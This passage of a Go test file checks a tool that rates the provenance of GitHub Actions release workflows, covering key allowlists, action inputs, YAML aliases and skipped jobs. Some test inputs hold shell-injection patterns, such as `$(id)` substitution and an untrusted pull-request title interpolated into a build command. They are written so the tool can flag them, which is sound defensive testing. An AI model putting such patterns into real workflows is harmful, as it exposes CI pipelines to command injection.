	other := "  other:\n    permissions: {}\n    runs-on: ubuntu-latest\n    steps:\n      - uses: actions/upload-artifact@v7\n        with: {name: sbom, path: out/dist, archive: false}\n"
	checkProducer(t, base+other, 2, uploadArtifactAction, "archive")
	checkProducer(t, strings.Replace(base, "path: dist", "path: dist\n          archive: false", 1), 2, "archive")
	assertIsolationCase(t, isolationProvenanceCase{caller: reusableJob("./.github/workflows/attest.yml") + other, reusable: base, level: 2, reason: "another caller job"})
}

// TestSkippedDependencyCredit distinguishes a skipped job from an uncertain condition.
func TestSkippedDependencyCredit(t *testing.T) {
	const skip = "  skip:\n    if: false\n    runs-on: ubuntu-latest\n    steps: [{run: make dist}]\n"
	const via = "  via:\n    needs: skip\n    runs-on: ubuntu-latest\n    steps: [{run: make dist}]\n"
	generator := reusableJob(slsaGeneratorWorkflows + "generator_generic_slsa3.yml@v2.1.0")
	for name, tc := range map[string]struct {
		call  string
		level int
	}{
		"aliased need":    {"x: &need skip\n" + generator + "    needs: [*need]\n" + skip, 0},
		"direct":          {generator + "    needs: skip\n" + skip, 0},
		"transitive":      {generator + "    needs: via\n" + via + skip, 0},
		"local":           {reusableJob("./.github/workflows/attest.yml") + "    needs: skip\n" + skip, 0},
		"own steps":       {"on: push\njobs:\n  sign:\n    needs: skip\n    runs-on: ubuntu-latest\n    steps:\n" + attestStep + skip, 0},
		"missing":         {generator + "    needs: missing\n", 0},
		"cycle":           {generator + "    needs: provenance\n", 0},
		"status override": {generator + "    needs: skip\n    if: always()\n" + skip, 2},
		"quoted function": {generator + "    needs: skip\n    if: github.ref == 'always()'\n" + skip, 0},
	} {
		t.Run(name, func(t *testing.T) {
			got := measure(t, map[string]string{releaseWorkflow: tc.call, ".github/workflows/attest.yml": buildScriptWorkflow("make dist")})
			if got.Level != tc.level || len(got.Uncredited) == 0 {
				t.Fatalf("got %+v, want level %d and reason", got, tc.level)
			}
		})
	}
}

// TestEscapedBlankReaders keeps real commands visible to the shared SBOM and cosign readers.
func TestEscapedBlankReaders(t *testing.T) {
	for _, blank := range []string{" ", "\t"} {
		line := "make dist\\" + blank
		cleaned, err := util.StripHashComments(line + " # comment\nmake dist")
		if err != nil || cleaned != line+"\nmake dist" {
			t.Fatalf("escaped separator: %q, %v", cleaned, err)
		}
		if got := util.StripLineComment(`make dist\\ # comment`, "#"); got != `make dist\\` {
			t.Fatalf("even escape: %q", got)
		}
		fields, err := ShellFields("make dist\\" + blank + "#x && syft dir:dist -o spdx-json=a && cosign sign app")
		var job jobProvenance
		job.readScript(fields)
		if err != nil || !runInvokesSBOMGenerator(fields) || !job.cosign {
			t.Fatalf("fields %q, err %v", fields, err)
		}
	}
}

// TestProducerStamps checks expansion in the original shell quoting context.
func TestProducerStamps(t *testing.T) {
	t.Run("ref expression", func(t *testing.T) {
		script := `go build -ldflags "-X main.version=${{ github.ref_name }}" .`
		checkProducer(t, buildScriptWorkflow(script), 2, "injection", `-ldflags "-X main.version=$GITHUB_REF_NAME"`)
	})
	for name, script := range map[string]string{
		"ref":        `go build -ldflags "-X main.version=$GITHUB_REF_NAME" .`,
		"braced ref": `go build -ldflags="-s -X=main.version=${GITHUB_REF_NAME}" .`,
		"sha":        `go build -ldflags "-X main.rev=$GITHUB_SHA -w" .`,
		"braced sha": `go build -ldflags="-X=main.rev=${GITHUB_SHA}" .`,
	} {
		t.Run(name, func(t *testing.T) { checkProducer(t, buildScriptWorkflow(script), 3) })
	}
	for name, script := range map[string]string{
		"unquoted":          `go build -ldflags=-X=main.version=$GITHUB_REF_NAME .`,
		"single quoted":     `go build -ldflags '-X main.rev=${GITHUB_SHA}' .`,
		"outside quotes":    `go build -ldflags "-X main.version="$GITHUB_REF_NAME .`,
		"default":           `go build -ldflags "-X main.version=${GITHUB_REF_NAME:-dev}" .`,
		"substitution":      `go build -ldflags "-X main.version=${GITHUB_REF_NAME/v/}" .`,
		"command":           `go build -ldflags "-X main.version=$(id)" .`,
		"other variable":    `go build -ldflags "-X main.version=$GITHUB_REF" .`,
		"other braced":      `go build -ldflags "-X main.version=${VERSION}" .`,
		"prefix":            `go build -ldflags "-X main.version=v$GITHUB_REF_NAME" .`,
		"suffix":            `go build -ldflags "-X main.version=${GITHUB_REF_NAME}.dev" .`,
		"concatenated":      `go build -ldflags "-X main.version=$GITHUB_REF_NAME$GITHUB_SHA" .`,
		"second variable":   `go build -ldflags "-X main.version=$GITHUB_REF_NAME -X main.rev=$GITHUB_SHA" .`,
		"assignment":        `GOOS=$GITHUB_SHA go build .`,
		"override":          `GITHUB_REF_NAME=dev go build -ldflags "-X main.version=$GITHUB_REF_NAME" .`,
		"other flag":        `go build -o "$GITHUB_SHA" .`,
		"sha outside stamp": `go build -o "${{ github.sha }}" .`,
		"split expression":  "go build -ldflags \"-X main.rev=$\\\n{{ github.sha }}\" .",
		"comment":           "# $GITHUB_REF_NAME\ngo build .",
		"pull request":      `go build -ldflags "-X main.version=${{ github.event.pull_request.title }}" .`,
	} {
		t.Run(name, func(t *testing.T) { checkProducer(t, buildScriptWorkflow(script), 2, "build job") })
	}
}

// TestProducerLayouts checks supported preparations and workflows outside the grammar.
func TestProducerLayouts(t *testing.T) {
	for name, script := range map[string]string{
		"revision":       `go build -ldflags="-s -w -X main.rev=${{ github.sha }}" .`,
		"literal":        `go build -ldflags=-X=main.version=1.0.0 .`,
		"modules":        "go mod download\ngo build .",
		"directory":      "mkdir -p dist\ngo build -o dist/app .",
		"Rust tests":     "cargo test\ncargo build --release",
		"pnpm install":   "pnpm install --frozen-lockfile\npnpm run build",
		"yarn immutable": "yarn install --immutable\nyarn build",
		"yarn frozen":    "yarn install --frozen-lockfile\nyarn build",
		"corepack":       "corepack enable\npnpm build",
		"two platforms":  "docker buildx build --platform linux/amd64,linux/arm64 .",
		"release":        "make release",
		"continuation":   "go build \\\n-o dist/app .",
		"comment":        "# local build\ngo build .",
	} {
		t.Run(name, func(t *testing.T) { checkProducer(t, buildScriptWorkflow(script), 3) })
	}
	for _, script := range []string{"goreleaser release --clean --config .goreleaser.yaml", "pnpm install --frozen-lockfile\npnpm -r build", "yarn install\nyarn build", "make -j4 dist", "go test ./... &&\ngo build ."} {
		checkProducer(t, buildScriptWorkflow(script), 2, "build job")
	}
	for _, action := range []string{"goreleaser/goreleaser-action@v6\n        with: {args: release --clean}", "docker/build-push-action@v6\n        with: {platforms: 'linux/amd64,linux/arm64'}", "step-security/harden-runner@v2"} {
		checkProducer(t, isolatedWorkflow("      - uses: "+action+"\n"+uploadDistStep, downloadDistStep+attestStep), 2, "uploader")
	}
}

// TestProducerKeySpace plants the other workflow syntax keys and an unknown extension.
func TestProducerKeySpace(t *testing.T) {
	base := buildScriptWorkflow("go build .")
	checkProducer(t, base, 3)
	for _, field := range []string{"if: true", "continue-on-error: false", "container: alpine", "services: {}", "strategy: {}", "env: {}", "defaults: {}", "concurrency: prod", "environment: prod", "with: {}", "secrets: inherit", "uses: org/project/.github/workflows/build.yml@v1", "snapshot: {}", "cache-mode: read", "future-job-key: false"} {
		key, _, _ := strings.Cut(field, ":")
		t.Run("job/"+key, func(t *testing.T) {
			checkProducer(t, strings.Replace(base, "  build:\n", "  build:\n    "+field+"\n", 1), 2, key)
		})
	}
	for _, field := range []string{"if: true", "continue-on-error: false", "env: {}", "timeout-minutes: 10", "working-directory: .", "shell: bash", "future-step-key: false"} {
		key, _, _ := strings.Cut(field, ":")
		t.Run("step/"+key, func(t *testing.T) {
			checkProducer(t, strings.Replace(base, "- run:", "- "+field+"\n        run:", 1), 2, key)
		})
	}
}

// TestProducerActionKeySpace plants every other input in the six upstream action.yml files.
func TestProducerActionKeySpace(t *testing.T) {
	for _, tc := range []struct{ action, inputs, forbidden string }{
		{"actions/checkout@v7", "fetch-depth: 0", "ref token ssh-key ssh-known-hosts ssh-strict ssh-user persist-credentials path clean filter sparse-checkout sparse-checkout-cone-mode fetch-tags show-progress lfs submodules set-safe-directory github-server-url allow-unsafe-pr-checkout"},
		{"actions/setup-go@v7", "cache: false, go-version-file: go.mod", "check-latest token cache-dependency-path architecture go-download-base-url"},
		{"actions/setup-node@v6", "package-manager-cache: false, node-version: '24'", "architecture check-latest registry-url scope token cache cache-dependency-path mirror mirror-token"},
		{"docker/setup-qemu-action@v3", "cache-image: false", "image platforms"},
		{"docker/setup-buildx-action@v4", "cache-binary: false", "version driver driver-opts buildkitd-flags buildkitd-config buildkitd-config-inline use name endpoint platforms append keep-state cleanup"},
		{"actions/upload-artifact@v7", "name: dist, path: dist, if-no-files-found: error", "retention-days compression-level overwrite include-hidden-files archive"},
	} {
		render := func(extra string) string {
			step := "      - uses: " + tc.action + "\n        with: {" + tc.inputs + extra + "}\n"
			if actionPath(tc.action) != uploadArtifactAction {
				step += uploadDistStep
			}
			return isolatedWorkflow("      - run: make dist\n"+step, downloadDistStep+attestStep)
		}
		checkProducer(t, render(""), 3)
		keys := strings.Fields(tc.forbidden + " future-input")
		for i := 0; i < len(keys) && i < maxRunScriptFields; i++ {
			key := keys[i]
			t.Run(tc.action+"/"+key, func(t *testing.T) {
				checkProducer(t, render(", "+key+": false"), 2, actionPath(tc.action), key, "Remove")
			})
		}
	}
}

// TestProducerTextEdits checks 300 seeded edits to raw run text through MeasureProvenance.
func TestProducerTextEdits(t *testing.T) {
	rng := rand.NewChaCha8([32]byte{21, 88, 10})
	for i := 0; i < 60; i++ {
		id := fmt.Sprintf("%d_%x", i, rng.Uint64())
		for _, script := range [...]string{
			"# ${{ inputs.note_" + id + " }}\ngo build .",
			"go build . # " + id,
			"# \\" + id + "\ngo build .",
			"go build -ldflags \"-X main.v=${{ inputs.v_" + id + " }}\" .",
			"go build ./pkg" + id + "\\ #x && make dist",
		} {
			checkProducer(t, buildScriptWorkflow(script), 2, "build job")
		}
	}
}

// TestProducerResolvedNodes checks both accepted and refused aliases at each mapping boundary.
func TestProducerResolvedNodes(t *testing.T) {
	base := buildScriptWorkflow("make dist")
	checkProducer(t, "x: &runner ubuntu-latest\n"+strings.Replace(base, "runs-on: ubuntu-latest", "runs-on: *runner", 1), 3)
	checkProducer(t, "x: &need [build]\n"+strings.Replace(base, "needs: [build]", "needs: *need", 1), 3)
	alias := strings.Replace(base, "- run: |\n          make dist", "- *step", 1)
	checkProducer(t, "x: &step {run: make dist}\n"+alias, 3)
	checkProducer(t, "x: &step {run: make dist, shell: bash}\n"+alias, 2, "shell")
	checkProducer(t, "x: &step {uses: actions/checkout@v7, run: make dist}\n"+alias, 2, "mixes")
	checkProducer(t, "x: &step {run: make dist, with: {}}\n"+alias, 2, "with")
	with := strings.Replace(base, "with:\n          name: dist\n          path: dist", "with: *inputs", 1)
	checkProducer(t, "x: &inputs {name: dist, path: dist}\n"+with, 3)
	checkProducer(t, "x: &inputs {name: dist, path: dist, archive: false}\n"+with, 2, "archive")
	for _, permission := range []string{"{contents: read}", "{id-token: write}", "{contents: '${{ inputs.level }}'}"} {
		doc := "x: &permission " + permission + "\n" + strings.Replace(base, "permissions:\n      contents: read", "permissions: *permission", 1)
		if permission == "{contents: read}" {
			checkProducer(t, doc, 3)
		} else {
			checkProducer(t, doc, 2, "job build")
		}
	}
	checkProducer(t, strings.Replace(base, "  build:\n", "  build:\n    outputs: {file: dist}\n", 1), 3)
	checkProducer(t, buildScriptWorkflow("go test ./... &&\ngo build ."), 2, "incomplete")
}

// guideWords renders one list of literal names for the release guide.
func guideWords(words []string) string {
	if len(words) == 0 {
		return "None"
	}
	return "`" + strings.Join(words, "`, `") + "`"
}

// producerTables derives the complete grammar tables from the checked rules.
func producerTables() string {
	var rows strings.Builder
	rows.WriteString("| Scope | Allowed keys |\n| :--- | :--- |\n")
	fmt.Fprintf(&rows, "| Job | %s |\n| Step | %s |\n\n", guideWords(producerJobKeys), guideWords(producerStepKeys))
	rows.WriteString("| Command | Role | Switches | Value options |\n| :--- | :--- | :--- | :--- |\n")
	for i := 0; i < len(buildCommands); i++ {
		cmd := buildCommands[i]
		role := "Prepare"
		if cmd.builds {
			role = "Build"
		}
		fmt.Fprintf(&rows, "| `%s` | %s | %s | %s |\n", strings.Join(cmd.prefix, " "), role, guideWords(cmd.switches), guideWords(cmd.options))
	}
	rows.WriteString("\n| Action | Required input | Allowed inputs and values |\n| :--- | :--- | :--- |\n")
	actions := util.SortedKeys(buildActions)
	for i := 0; i < len(actions) && i < maxRunScriptFields; i++ {
		rule := buildActions[actions[i]]
		keys := util.SortedKeys(rule.inputs)
		for j := 0; j < len(keys) && j < maxRunScriptFields; j++ {
			keys[j] += "=" + rule.inputs[keys[j]]
		}
		fmt.Fprintf(&rows, "| `%s` | %s | %s |\n", actions[i], cmp.Or(rule.required, "None"), guideWords(keys))
	}
	return rows.String()
}

// TestProducerGuide detects additions, omissions and changes to any table cell.
func TestProducerGuide(t *testing.T) {
	guide := readOptionalFile(t, engineRoot+"/docs/guides/releasing.md")
	_, rest, opened := strings.Cut(guide, "<!-- producer-grammar -->\n\n")
	got, _, closed := strings.Cut(rest, "\n<!-- /producer-grammar -->")
	want := producerTables()
	if !opened || !closed || got != want {
		t.Fatalf("release guide grammar differs, want:\n%s", want)
	}
	if strings.Replace(got, "-trimpath", "-unlisted", 1) == want {
		t.Fatal("planted unlisted flag went undetected")
	}
}
